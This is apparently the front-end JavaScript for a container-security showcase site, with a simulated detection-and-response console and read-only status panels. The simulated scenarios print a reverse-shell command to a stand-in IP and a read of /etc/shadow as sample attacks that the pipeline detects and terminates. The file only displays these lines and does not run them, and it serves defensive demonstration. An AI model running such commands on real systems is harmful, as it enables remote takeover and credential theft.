/* Secure Container Sandbox — Showcase Website | Vanilla JavaScript */

"use strict";

/* Footer year */
document.getElementById("year").textContent = new Date().getFullYear();

/* Navbar scroll state */
const navbar = document.getElementById("navbar");
window.addEventListener("scroll", () => {
  navbar.classList.toggle("scrolled", window.scrollY > 20);
});

/* Mobile menu */
const hamburger = document.getElementById("hamburger");
const navLinks = document.getElementById("nav-links");

hamburger.addEventListener("click", () => {
  const open = navLinks.classList.toggle("open");
  hamburger.classList.toggle("open", open);
  hamburger.setAttribute("aria-expanded", String(open));
});

navLinks.querySelectorAll("a").forEach((link) => {
  link.addEventListener("click", () => {
    navLinks.classList.remove("open");
    hamburger.classList.remove("open");
    hamburger.setAttribute("aria-expanded", "false");
  });
});

/* Scroll reveal */
const revealObserver = new IntersectionObserver(
  (entries) => {
    entries.forEach((entry) => {
      if (entry.isIntersecting) {
        entry.target.classList.add("visible");
        revealObserver.unobserve(entry.target);
      }
    });
  },
  { threshold: 0.12 }
);
document.querySelectorAll(".reveal").forEach((el) => revealObserver.observe(el));

/* Hero stat counters */
function countUp(el) {
  const target = parseInt(el.dataset.count, 10);
  const duration = 1200;
  const start = performance.now();
  function tick(now) {
    const progress = Math.min((now - start) / duration, 1);
    const eased = 1 - Math.pow(1 - progress, 3);
    el.textContent = Math.round(target * eased) + (target === 100 ? "%" : "");
    if (progress < 1) requestAnimationFrame(tick);
  }
  requestAnimationFrame(tick);
}

const statObserver = new IntersectionObserver(
  (entries) => {
    entries.forEach((entry) => {
      if (entry.isIntersecting) {
        countUp(entry.target);
        statObserver.unobserve(entry.target);
      }
    });
  },
  { threshold: 0.6 }
);
document.querySelectorAll(".stat-num").forEach((el) => statObserver.observe(el));

/* Demo: simulated detection -> response pipeline.
   Front-end simulation only. Module 5 response is depicted as deterministic,
   rule-based enforcement. Module 7 AI is advisory-only and never enforces. */
const demoConsole = document.getElementById("demo-console");
const demoVerdict = document.getElementById("demo-verdict");

const SCENARIOS = {
  "reverse-shell": {
    label: "Reverse Shell Attempt",
    steps: [
      { type: "info", text: "[workload] sh -c 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'" },
      { type: "detect", text: "[falco] WARNING Suspicious outbound shell detected (container=sandbox-demo, user=root)" },
      { type: "info", text: "[pipeline] Event captured and correlated -> workload=sandbox-demo" },
      { type: "info", text: "[pipeline] Evaluating deterministic response rules (rule-set v1) ..." },
      { type: "response", text: "[response] MATCH: rule 'deny-reverse-shell' -> ENFORCE: terminate workload" },
      { type: "response", text: "[response] Workload 'sandbox-demo' terminated - threat contained" },
      { type: "ok", text: "[archival] Event + response action archived to AWS / logged to CloudWatch" },
      { type: "ok", text: "[ai-advisory] AI generates advisory summary for analyst review (advisory only - no enforcement)" }
    ],
    verdict: { text: "RESULT: Threat contained - deterministic rule 'deny-reverse-shell' enforced.", cls: "verdict-blocked" }
  },
  "sensitive-read": {
    label: "Sensitive File Read",
    steps: [
      { type: "info", text: "[workload] cat /etc/shadow" },
      { type: "detect", text: "[falco] WARNING Read of sensitive file outside allowed set (container=sandbox-demo)" },
      { type: "info", text: "[pipeline] Event captured and correlated -> workload=sandbox-demo" },
      { type: "info", text: "[pipeline] Evaluating deterministic response rules (rule-set v1) ..." },
      { type: "response", text: "[response] MATCH: rule 'deny-sensitive-read' -> ENFORCE: kill offending process + alert" },
      { type: "response", text: "[response] Offending process terminated - workload retained under watch" },
      { type: "ok", text: "[archival] Event + response action archived to AWS / logged to CloudWatch" },
      { type: "ok", text: "[ai-advisory] AI provides advisory context for analyst investigation (advisory only - no enforcement)" }
    ],
    verdict: { text: "RESULT: Rule 'deny-sensitive-read' enforced - offending process terminated.", cls: "verdict-blocked" }
  },
  "normal": {
    label: "Normal Workload",
    steps: [
      { type: "info", text: "[workload] python3 app.py --serve --port 8080" },
      { type: "info", text: "[falco] Runtime activity within expected behavioural baseline" },
      { type: "info", text: "[pipeline] No rule matches - no response action required" },
      { type: "ok", text: "[archival] Routine events logged to CloudWatch (observability layer)" },
      { type: "ok", text: "[ai-advisory] AI may offer advisory observations for review (advisory only - no enforcement)" }
    ],
    verdict: { text: "RESULT: No threats detected - workload continues running normally.", cls: "verdict-safe" }
  }
};

const LINE_CLASS = { info: "console-info", detect: "console-detect", response: "console-response", ok: "console-ok" };

function appendLine(text, type) {
  const line = document.createElement("div");
  line.className = "console-line " + (LINE_CLASS[type] || "console-muted");
  line.textContent = text;
  demoConsole.appendChild(line);
  demoConsole.scrollTop = demoConsole.scrollHeight;
}

let demoRunning = false;

function runScenario(key) {
  if (demoRunning) return;
  const scenario = SCENARIOS[key];
  if (!scenario) return;

  demoRunning = true;
  demoVerdict.textContent = "";
  demoVerdict.className = "demo-verdict";

  appendLine("", "muted");
  appendLine("$ Starting simulation: " + scenario.label, "muted");

  let i = 0;
  const stepDelay = 650;

  (function next() {
    if (i < scenario.steps.length) {
      const step = scenario.steps[i++];
      appendLine(step.text, step.type);
      setTimeout(next, stepDelay);
    } else {
      demoVerdict.textContent = scenario.verdict.text;
      demoVerdict.classList.add(scenario.verdict.cls);
      demoRunning = false;
    }
  })();
}

document.querySelectorAll(".demo-btn").forEach((btn) => {
  btn.addEventListener("click", () => runScenario(btn.dataset.scenario));
});

document.getElementById("demo-clear").addEventListener("click", () => {
  if (demoRunning) return;
  demoConsole.innerHTML = '<div class="console-line console-muted">$ Console cleared. Run a scenario above.</div>';
  demoVerdict.textContent = "";
  demoVerdict.className = "demo-verdict";
});

/* ---- Image Security Scan (Module 2) ---------------------------------- */
var scanImageInput = document.getElementById("scan-image-input");
var scanBtn = document.getElementById("scan-btn");
var scanState = document.getElementById("scan-state");
var scanResult = document.getElementById("scan-result");

function apiPost(name, body) {
  var controller = new AbortController();
  var timer = setTimeout(function () { controller.abort(); }, API_TIMEOUT_MS);
  return fetch(API_BASE_URL + API_ENDPOINTS[name], {
    method: "POST",
    signal: controller.signal,
    headers: { "Content-Type": "application/json", Accept: "application/json" },
    body: JSON.stringify(body),
  }).then(function (resp) {
    clearTimeout(timer);
    if (!resp.ok) throw new Error("HTTP " + resp.status);
    return resp.json();
  }).catch(function (err) {
    clearTimeout(timer);
    if (err && err.name === "AbortError") {
      throw new Error("timeout");
    }
    throw err;
  });
}

function renderScanResult(data) {
  scanResult.innerHTML = "";
  if (!data || data.error) {
    scanState.innerHTML = pill("Error", "error");
    var msg = data && data.detail ? data.detail : "Scan unavailable";
    scanResult.innerHTML = '<div class="scan-details">' + esc(msg) + "</div>";
    return;
  }
  var result = data.result;
  if (result === "PASS") {
    scanState.innerHTML = pill("PASS", "ok");
    var details = '<div class="scan-details">';
    details += "<div>Image: " + esc(data.image || "unknown") + "</div>";
    details += "<div>Total HIGH/CRITICAL vulnerabilities: " + esc(String(data.total_vulns || 0)) + "</div>";
    details += "<div>All vulnerabilities: " + esc(String(data.all_vulns_count || 0)) + "</div>";
    if (data.by_severity && Object.keys(data.by_severity).length > 0) {
      details += "<div>By severity: " + esc(JSON.stringify(data.by_severity)) + "</div>";
    }
    details += "</div>";
    scanResult.innerHTML = '<span class="scan-badge pass">PASS</span>' + details;
  } else if (result === "BLOCK") {
    scanState.innerHTML = pill("BLOCK", "off");
    var details = '<div class="scan-details">';
    details += "<div>Image: " + esc(data.image || "unknown") + "</div>";
    details += "<div>Total HIGH/CRITICAL vulnerabilities: " + esc(String(data.total_vulns || 0)) + "</div>";
    details += "<div>All vulnerabilities: " + esc(String(data.all_vulns_count || 0)) + "</div>";
    if (data.by_severity && Object.keys(data.by_severity).length > 0) {
      details += "<div>By severity: " + esc(JSON.stringify(data.by_severity)) + "</div>";
    }
    details += "</div>";
    scanResult.innerHTML = '<span class="scan-badge block">BLOCK</span>' + details;
  } else {
    scanState.innerHTML = pill("Error", "error");
    scanResult.innerHTML = '<div class="scan-details">' + esc(data.error || "Unknown scan result") + "</div>";
  }
}

function handleScan() {
  var image = scanImageInput.value.trim();
  if (!image) {
    scanState.innerHTML = pill("Enter an image reference", "warn");
    scanResult.innerHTML = "";
    return;
  }
  scanBtn.disabled = true;
  scanBtn.textContent = "Scanning\u2026";
  scanState.innerHTML = '<span class="scan-badge scanning">Scanning\u2026</span>';
  scanResult.innerHTML = "";

  apiPost("securityScanPost", { image: image })
    .then(function (data) {
      renderScanResult(data);
    })
    .catch(function (err) {
      scanState.innerHTML = pill("Unavailable", "off");
      scanResult.innerHTML = '<div class="scan-details">' + esc(err.message || "Scan unavailable") + "</div>";
    })
    .finally(function () {
      scanBtn.disabled = false;
      scanBtn.textContent = "Scan";
    });
}

scanBtn.addEventListener("click", handleScan);

/* =====================================================================
    Live Read-only API Integration (Task 3)
    ---------------------------------------------------------------------
    Connects the static website to the Phase 1 read-only Flask API
    (app/api.py). Everything here is READ-ONLY: it never writes, never
    triggers detection/response/AI, and never performs AWS operations.
    ===================================================================== */

/* ---- Configuration ---------------------------------------------------
    Change API_BASE_URL to the deployed backend URL when the site is
    hosted on S3. For local development keep http://127.0.0.1:5000.
    This is the ONLY place the backend URL needs to be configured.
    No credentials are ever placed here. */
var API_BASE_URL = "http://127.0.0.1:5000"; // <-- set deployed backend URL here
var API_TIMEOUT_MS = 8000;   // abort a request after this long
var AUTO_REFRESH_MS = 20000; // conservative periodic refresh (10-30s)
var DETECTION_LIMIT = 8;     // events shown per refresh
var INCIDENT_LIMIT = 8;      // incidents shown per refresh
var AWS_LOG_LIMIT = 5;       // mirrored CloudWatch entries shown per refresh

var API_ENDPOINTS = {
  health: "/api/health",
  modules: "/api/modules",
  sandbox: "/api/sandbox",
  detections: "/api/detections?limit=" + DETECTION_LIMIT,
  incidents: "/api/incidents?limit=" + INCIDENT_LIMIT,
  securityScan: "/api/security/scan",
  securityScanPost: "/api/security/scan",
  aiAnalysis: "/api/ai/analysis?limit=" + DETECTION_LIMIT,
  aiReports: "/api/ai/reports",
  aws: "/api/aws/status",
  awsLogs: "/api/aws/logs?limit=" + AWS_LOG_LIMIT,
  config: "/api/config",
};

/* ---- DOM handles ----------------------------------------------------- */
const connDot = document.getElementById("conn-dot");
const connText = document.getElementById("conn-text");
const btnRefresh = document.getElementById("btn-refresh");
const statusHint = document.getElementById("status-hint");
const statusGrid = document.getElementById("status-grid");
const moduleStatusEls = document.querySelectorAll(".module-status");
const detectionState = document.getElementById("detection-state");
const detectionList = document.getElementById("detection-list");
const incidentState = document.getElementById("incident-state");
const incidentList = document.getElementById("incident-list");
const detectionEmpty = document.getElementById("detection-empty");
const incidentEmpty = document.getElementById("incident-empty");
const securityScanState = document.getElementById("security-scan-state");
const securityScanList = document.getElementById("security-scan-list");
const securityScanEmpty = document.getElementById("security-scan-empty");
const aiAnalysisState = document.getElementById("ai-analysis-state");
const aiAnalysisList = document.getElementById("ai-analysis-list");
const aiAnalysisEmpty = document.getElementById("ai-analysis-empty");
const aiReportsState = document.getElementById("ai-reports-state");
const aiReportsList = document.getElementById("ai-reports-list");
const aiReportsEmpty = document.getElementById("ai-reports-empty");
const awsLiveStatus = document.getElementById("aws-live-status");
const awsLogsState = document.getElementById("aws-logs-state");
const awsLogsList = document.getElementById("aws-logs-list");

/* ---- Helpers ---------------------------------------------------------- */
function esc(value) {
  return String(value == null ? "" : value)
    .replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;").replace(/'/g, "&#39;");
}

function pubDate(iso) {
  if (!iso) return "";
  const d = new Date(iso);
  if (Number.isNaN(d.getTime())) return esc(iso);
  return esc(d.toLocaleString());
}

/* ---- API connection layer -------------------------------------------- */
async function apiGet(name) {
  const controller = new AbortController();
  const timer = setTimeout(function () { controller.abort(); }, API_TIMEOUT_MS);
  try {
    const resp = await fetch(API_BASE_URL + API_ENDPOINTS[name], {
      signal: controller.signal,
      headers: { Accept: "application/json" },
    });
    if (!resp.ok) throw new Error("HTTP " + resp.status);
    const data = await resp.json();
    return data;
  } catch (err) {
    if (err && err.name === "AbortError") {
      throw new Error("timeout");
    }
    throw err;
  } finally {
    clearTimeout(timer);
  }
}

/* ---- Connection indicator -------------------------------------------- */
function renderConnection(health) {
  if (health && health.ok && health.status === "healthy") {
    connDot.className = "conn-dot ok";
    connText.textContent = "Backend Connected";
    connText.className = "conn-text";
    return "ok";
  }
  if (health && health.ok) {
    connDot.className = "conn-dot warn";
    connText.textContent = "Backend Degraded";
    connText.className = "conn-text warn";
    return "warn";
  }
  connDot.className = "conn-dot off";
  connText.textContent = "Backend Unavailable";
  connText.className = "conn-text off";
  return "off";
}

function pill(text, state) {
  return '<span class="status-pill pill-' + state + '">' + esc(text) + "</span>";
}

/* ---- Status grid row ---------------------------------------- */
function statusRow(label, value, state, note) {
  const row = document.createElement("div");
  row.className = "status-row";
  row.innerHTML =
    '<div class="status-label">' + esc(label) + "</div>" +
    '<div class="status-value">' + pill(value, state) + "</div>" +
    (note ? '<div class="status-note">' + esc(note) + "</div>" : "");
  return row;
}

/* ---- Module cards ------------------------------------------- */
function renderModules(modules) {
  moduleStatusEls.forEach((el) => {
    if (!modules) {
      el.innerHTML = pill("Unavailable", "off");
      return;
    }
    const num = Number(el.getAttribute("data-module"));
    const mod = modules[num] || modules["m" + num] || modules[num - 1];
    if (!mod) {
      el.innerHTML = pill("Unknown", "neutral");
      return;
    }
    if (mod.implemented === false) {
      el.innerHTML = pill("Not Implemented", "off");
      return;
    }
    if (mod.present === false) {
      el.innerHTML = pill("Not Found", "off");
      return;
    }
    if (mod.runtime_verified === true) {
      el.innerHTML = pill("Verified", "ok");
    } else if (mod.runtime_verified === false) {
      el.innerHTML = pill("Not Verified", "warn") +
        '<small style="display:block;margin-top:0.3rem;color:var(--muted);font-size:0.7rem;">runtime unavailable</small>';
    } else {
      el.innerHTML = pill("Implemented", "warn");
    }
  });
}

/* ---- Detection events --------------------------------------- */
function renderDetections(detections) {
  detectionEmpty.style.display = "none";
  if (!detections || detections.error) {
    detectionState.innerHTML = pill("Unavailable", "off");
    detectionList.innerHTML = "";
    return;
  }
  const count = detections.count || 0;
  if (!detections.available || !detections.events || detections.events.length === 0) {
    detectionState.innerHTML = pill("No Events", "muted");
    detectionList.innerHTML = "";
    detectionEmpty.style.display = "";
    return;
  }
  detectionState.innerHTML = pill(count + " event" + (count === 1 ? "" : "s"), "ok");
  detectionList.innerHTML = detections.events.map((evt) => {
    const sev = (evt.severity || "INFO").toUpperCase();
    const rule = evt.rule || evt.event_name || evt.alert_name || evt.rule_name || "Unnamed event";
    const workload = [evt.container, evt.pod, evt.workload, evt.deployment]
      .filter(Boolean).join(" / ") || "&mdash;";
    return '<div class="live-item sev-' + sev + '">' +
      '<div class="live-item-head">' +
      '<span class="live-time">' + pubDate(evt.timestamp || evt.time || evt.date) + "</span>" +
      '<span class="live-sev sev-badge">' + esc(sev) + "</span>" +
      "</div>" +
      '<div class="live-rule">' + esc(rule) + "</div>" +
      (workload !== "&mdash;" ? '<div class="live-meta">' + esc(workload) + "</div>" : "") +
      "</div>";
    }).join("");
}

/* ---- AWS section detail (aws-live-status element) ------------- */
function renderAWSStatus(aws) {
  if (!aws || aws.error) {
    awsLiveStatus.innerHTML = pill("Unavailable", "off");
    return;
  }
  if (!aws.configured) {
    awsLiveStatus.innerHTML = pill("Not Configured", "off") +
      '<small style="display:block;margin-top:0.3rem;color:var(--muted);font-size:0.7rem;">' +
      "AWS integration not configured</small>";
    return;
  }
  const flags = [];
  if (aws.cli_installed) flags.push("AWS CLI present");
  Object.keys(aws.variables_set || {}).forEach((k) => {
    if (aws.variables_set[k]) flags.push(k + " set");
  });
  awsLiveStatus.innerHTML = pill("Configured", "ok") +
    '<small style="display:block;margin-top:0.3rem;color:var(--muted);font-size:0.7rem;">' +
    esc(flags.join(" \u00b7 ")) + "</small>";
}

/* ---- AWS CloudWatch observability (read-only, server-proxied) ----
    Renders only events the backend reports from the real AWS CLI; when AWS
    is unconfigured/unreachable it shows an honest "Unavailable" state and
    never fabricates mirrored data. */
function renderAWSLogs(awsLogs) {
  if (!awsLogs || awsLogs.error) {
    awsLogsState.innerHTML = pill("Unavailable", "off");
    awsLogsList.innerHTML = "";
    return;
  }
  const count = awsLogs.count || 0;
  if (!awsLogs.available || count === 0) {
    const reason = awsLogs.reason === "not_configured" ? "AWS not configured"
      : awsLogs.reason === "aws_cli_missing" ? "AWS CLI not available"
      : awsLogs.reason === "logs_unreadable" ? "CloudWatch unreachable"
      : (awsLogs.reason || "no mirrored events available");
    awsLogsState.innerHTML = pill("Unavailable", "off");
    awsLogsList.innerHTML = '<div class="live-meta">' + esc(reason) + "</div>";
    return;
  }
  awsLogsState.innerHTML = pill(count + " mirrored event" + (count === 1 ? "" : "s"), "ok");
  awsLogsList.innerHTML = awsLogs.records.map((rec) => {
    const ts = rec && rec.timestamp != null
      ? new Date(Number(rec.timestamp)).toLocaleString() : "";
    return '<div class="live-item">' +
      '<div class="live-item-head"><span class="live-time">' + esc(ts) + "</span></div>" +
      '<div class="live-rule">' + esc((rec && rec.message) || "") + "</div>" +
      "</div>";
  }).join("");
}

function renderIncidents(incidents) {
  incidentEmpty.style.display = "none";
  if (!incidents || incidents.error) {
    incidentState.innerHTML = pill("Unavailable", "off");
    incidentList.innerHTML = "";
    return;
  }
  const count = incidents.count || 0;
  if (!incidents.available || !incidents.incidents || incidents.incidents.length === 0) {
    incidentState.innerHTML = pill("No Incidents", "muted");
    incidentList.innerHTML = "";
    incidentEmpty.style.display = "";
    return;
  }
  incidentState.innerHTML = pill(count + " incident" + (count === 1 ? "" : "s"), "ok");
  incidentList.innerHTML = incidents.incidents.map((inc) => {
    const actions = inc.actions ? inc.actions.map((a) => a.action || a.type || a).join(", ") : "";
    const workload = inc.workload || inc.pod || inc.container || "&mdash;";
    return '<div class="live-item">' +
      '<div class="live-item-head">' +
      '<span class="live-time">' + pubDate(inc.timestamp || inc.time || inc.date) + "</span>" +
      '<span class="live-sev sev-badge">' + esc(inc.status || "open") + "</span>" +
      "</div>" +
      '<div class="live-rule">' + esc(inc.incident_id || inc.event || inc.rule || "Incident") + "</div>" +
      '<div class="live-meta">Workload: ' + esc(workload) + (actions ? " | Actions: " + esc(actions) : "") + "</div>" +
      "</div>";
  }).join("");
}

/* ---- Security scan (Module 2) ---------------------------------- */
function renderSecurityScan(scan) {
  securityScanEmpty.style.display = "none";
  if (!scan || scan.error) {
    securityScanState.innerHTML = pill("Unavailable", "off");
    securityScanList.innerHTML = "";
    return;
  }
  if (!scan.available || !scan.report) {
    securityScanState.innerHTML = pill("No Report", "muted");
    securityScanList.innerHTML = "";
    securityScanEmpty.style.display = "";
    return;
  }
  const report = scan.report;
  const artifact = report.ArtifactName || "unknown";
  const results = report.Results || [];
  let critical = 0;
  let high = 0;
  let medium = 0;
  let low = 0;
  for (const r of results) {
    for (const pkg of (r.Packages || [])) {
      const sev = (pkg.Severity || "").toUpperCase();
      if (sev === "CRITICAL") critical++;
      else if (sev === "HIGH") high++;
      else if (sev === "MEDIUM") medium++;
      else if (sev === "LOW") low++;
    }
  }
  const blocked = critical > 0 || high > 0;
  securityScanState.innerHTML = pill(blocked ? "Blocked" : "Passed", blocked ? "off" : "ok") +
    '<small style="display:block;margin-top:0.3rem;color:var(--muted);font-size:0.7rem;">' +
    esc(artifact) + " — C:" + critical + " H:" + high + " M:" + medium + " L:" + low + "</small>";
  securityScanList.innerHTML = "";
}

/* ---- AI analysis (Module 7, advisory-only) --------------------- */
function renderAIAnalysis(analysis) {
  aiAnalysisEmpty.style.display = "none";
  if (!analysis || analysis.error) {
    aiAnalysisState.innerHTML = pill("Unavailable", "off");
    aiAnalysisList.innerHTML = "";
    return;
  }
  const count = analysis.count || 0;
  if (!analysis.available || !analysis.records || analysis.records.length === 0) {
    aiAnalysisState.innerHTML = pill("No Records", "muted");
    aiAnalysisList.innerHTML = "";
    aiAnalysisEmpty.style.display = "";
    return;
  }
  aiAnalysisState.innerHTML = pill(count + " record" + (count === 1 ? "" : "s"), "ok") +
    '<span class="tag-advisory" style="margin-left:0.5rem;">Advisory Only</span>';
  aiAnalysisList.innerHTML = analysis.records.map((rec) => {
    const sev = (rec.severity || "INFO").toUpperCase();
    const rule = rec.rule || rec.event_name || "Unnamed";
    return '<div class="live-item">' +
      '<div class="live-item-head">' +
      '<span class="live-time">' + pubDate(rec.time || rec.timestamp || rec.date) + "</span>" +
      '<span class="live-sev sev-badge">' + esc(sev) + "</span>" +
      "</div>" +
      '<div class="live-rule">' + esc(rule) + "</div>" +
      "</div>";
  }).join("");
}

/* ---- AI reports (Module 7, advisory-only) ---------------------- */
function renderAIReports(reports) {
  aiReportsEmpty.style.display = "none";
  if (!reports || reports.error) {
    aiReportsState.innerHTML = pill("Unavailable", "off");
    aiReportsList.innerHTML = "";
    return;
  }
  const items = reports.reports || [];
  if (items.length === 0) {
    aiReportsState.innerHTML = pill("No Reports", "muted");
    aiReportsList.innerHTML = "";
    aiReportsEmpty.style.display = "";
    return;
  }
  aiReportsState.innerHTML = pill(items.length + " report" + (items.length === 1 ? "" : "s"), "ok") +
    '<span class="tag-advisory" style="margin-left:0.5rem;">Advisory Only</span>';
  aiReportsList.innerHTML = items.map((r) => {
    const size = r.size == null ? "" : " (" + r.size + " bytes)";
    return '<div class="live-item">' +
      '<div class="live-rule">' + esc(r.name) + '</div>' +
      '<div class="live-meta">' + esc("Report" + size) + '</div>' +
      "</div>";
  }).join("");
}


/* ---- Status grid orchestration -------------------------------- */
function renderStatusGrid(data) {
  const rows = [];

  // API connectivity
  const connState = renderConnection(data.health);
  rows.push(statusRow("API",
    connState === "ok" ? "Online" : (connState === "warn" ? "Degraded" : "Offline"),
    connState, "read-only API"));

  // Modules
  const modules = data.modules && data.modules.modules ? data.modules.modules : null;
  const modKeys = modules ? Object.keys(modules) : [];
  if (modKeys.length > 0) {
    let implemented = 0;
    let verified = 0;
    modKeys.forEach((k) => {
      const m = modules[k];
      if (!m || m.status === "missing") return;
      implemented++;
      if (m.runtime_verified === true) verified++;
    });
    rows.push(statusRow("Modules", implemented + " implemented",
      verified > 0 ? "ok" : "warn",
      verified > 0 ? verified + " runtime-verified" : "presence-based, not runtime-verified"));
  } else {
    rows.push(statusRow("Modules", "Unavailable", "off", "API unreachable"));
  }

  // Sandbox
  const sb = data.sandbox;
  if (!sb) {
    rows.push(statusRow("Sandbox", "Unavailable", "off", "status unavailable"));
  } else if (sb.available) {
    const controls = sb.security_controls || {};
    const allOk = Object.keys(controls).length > 0 &&
      Object.values(controls).every(Boolean);
    rows.push(statusRow("Sandbox", allOk ? "Verified" : "Not Verified",
      allOk ? "ok" : "warn",
      sb.namespace || "cluster reachable"));
  } else {
    rows.push(statusRow("Sandbox", "Unavailable", "off", sb.reason || "cluster unreachable"));
  }

  // AWS
  const aws = data.aws;
  if (!aws) {
    rows.push(statusRow("AWS", "Unavailable", "off", "status unavailable"));
  } else if (aws.configured) {
    rows.push(statusRow("AWS", "Configured", "ok", "archival (Module 6)"));
  } else {
    rows.push(statusRow("AWS", "Not Configured", "off", "no AWS config"));
  }

  // Detections
  const det = data.detections;
  if (!det) {
    rows.push(statusRow("Detections", "Unavailable", "off", "API unreachable"));
  } else if (det.available && det.count > 0) {
    rows.push(statusRow("Detections", det.count + " event" + (det.count === 1 ? "" : "s"), "ok", "Falco (Module 4)"));
  } else {
    rows.push(statusRow("Detections", "No Events", "muted", det.error || "no logged events"));
  }

  // Incidents
  const inc = data.incidents;
  if (!inc) {
    rows.push(statusRow("Incidents", "Unavailable", "off", "API unreachable"));
  } else if (inc.available && inc.count > 0) {
    rows.push(statusRow("Incidents", inc.count + " incident" + (inc.count === 1 ? "" : "s"), "ok", "Module 5 audit"));
  } else {
    rows.push(statusRow("Incidents", "No Incidents", "muted", inc.error || "no recorded incidents"));
  }

  statusGrid.innerHTML = "";
  rows.forEach((row) => statusGrid.appendChild(row));
}

/* ---- Main refresh orchestrator -------------------------------- */
async function refreshStatus() {
  btnRefresh.disabled = true;
  btnRefresh.textContent = "Refreshing\u2026";
  statusHint.textContent = "Refreshing live status\u2026";

  const data = {
    health: null,
    modules: null,
    sandbox: null,
    detections: null,
    incidents: null,
    securityScan: null,
    aiAnalysis: null,
    aiReports: null,
    aws: null,
    awsLogs: null,
    config: null,
  };

  // All read-only fetches run concurrently; each failure is captured,
  // never silently converted into a fake success.
  await Promise.all([
    apiGet("health").then((d) => { data.health = d; })
      .catch((e) => { data.health = { error: e.message }; }),
    apiGet("modules").then((d) => { data.modules = d; })
      .catch((e) => { data.modules = { error: e.message }; }),
    apiGet("sandbox").then((d) => { data.sandbox = d; })
      .catch((e) => { data.sandbox = { error: e.message }; }),
    apiGet("detections").then((d) => { data.detections = d; })
      .catch((e) => { data.detections = { error: e.message }; }),
    apiGet("incidents").then((d) => { data.incidents = d; })
      .catch((e) => { data.incidents = { error: e.message }; }),
    apiGet("securityScan").then((d) => { data.securityScan = d; })
      .catch((e) => { data.securityScan = { error: e.message }; }),
    apiGet("aiAnalysis").then((d) => { data.aiAnalysis = d; })
      .catch((e) => { data.aiAnalysis = { error: e.message }; }),
    apiGet("aiReports").then((d) => { data.aiReports = d; })
      .catch((e) => { data.aiReports = { error: e.message }; }),
    apiGet("aws").then((d) => { data.aws = d; })
      .catch((e) => { data.aws = { error: e.message }; }),
    apiGet("awsLogs").then((d) => { data.awsLogs = d; })
      .catch((e) => { data.awsLogs = { error: e.message }; }),
    apiGet("config").then((d) => { data.config = d; })
      .catch((e) => { data.config = { error: e.message }; }),
  ]);

  const apiOnline = !!(data.health && data.health.ok && !data.health.error);

  // Render every section from the collected data.
  renderConnection(apiOnline ? data.health : null);
  renderStatusGrid(data);

  if (data.modules && data.modules.modules) {
    renderModules(data.modules.modules);
  } else {
    renderModules(null);
  }

  renderDetections(data.detections);
  renderIncidents(data.incidents);
  renderSecurityScan(data.securityScan);
  renderAIAnalysis(data.aiAnalysis);
  renderAIReports(data.aiReports);
  renderAWSStatus(data.aws);
  renderAWSLogs(data.awsLogs);

  statusHint.textContent = apiOnline
    ? "Connected to the read-only backend API. No write or response actions are performed."
    : "Backend API unavailable (" + (data.health.error || "connection failed") +
      "). No data is fabricated \u2014 all sections show unavailability states.";

  btnRefresh.disabled = false;
  btnRefresh.textContent = "Refresh Status";
}

/* ---- Init: refresh button + conservative auto-refresh --------- */
function initLiveStatus() {
  btnRefresh.addEventListener("click", function () { refreshStatus(); });
  refreshStatus();
  setInterval(function () { refreshStatus(); }, AUTO_REFRESH_MS);
}

if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", initLiveStatus);
} else {
  initLiveStatus();
}
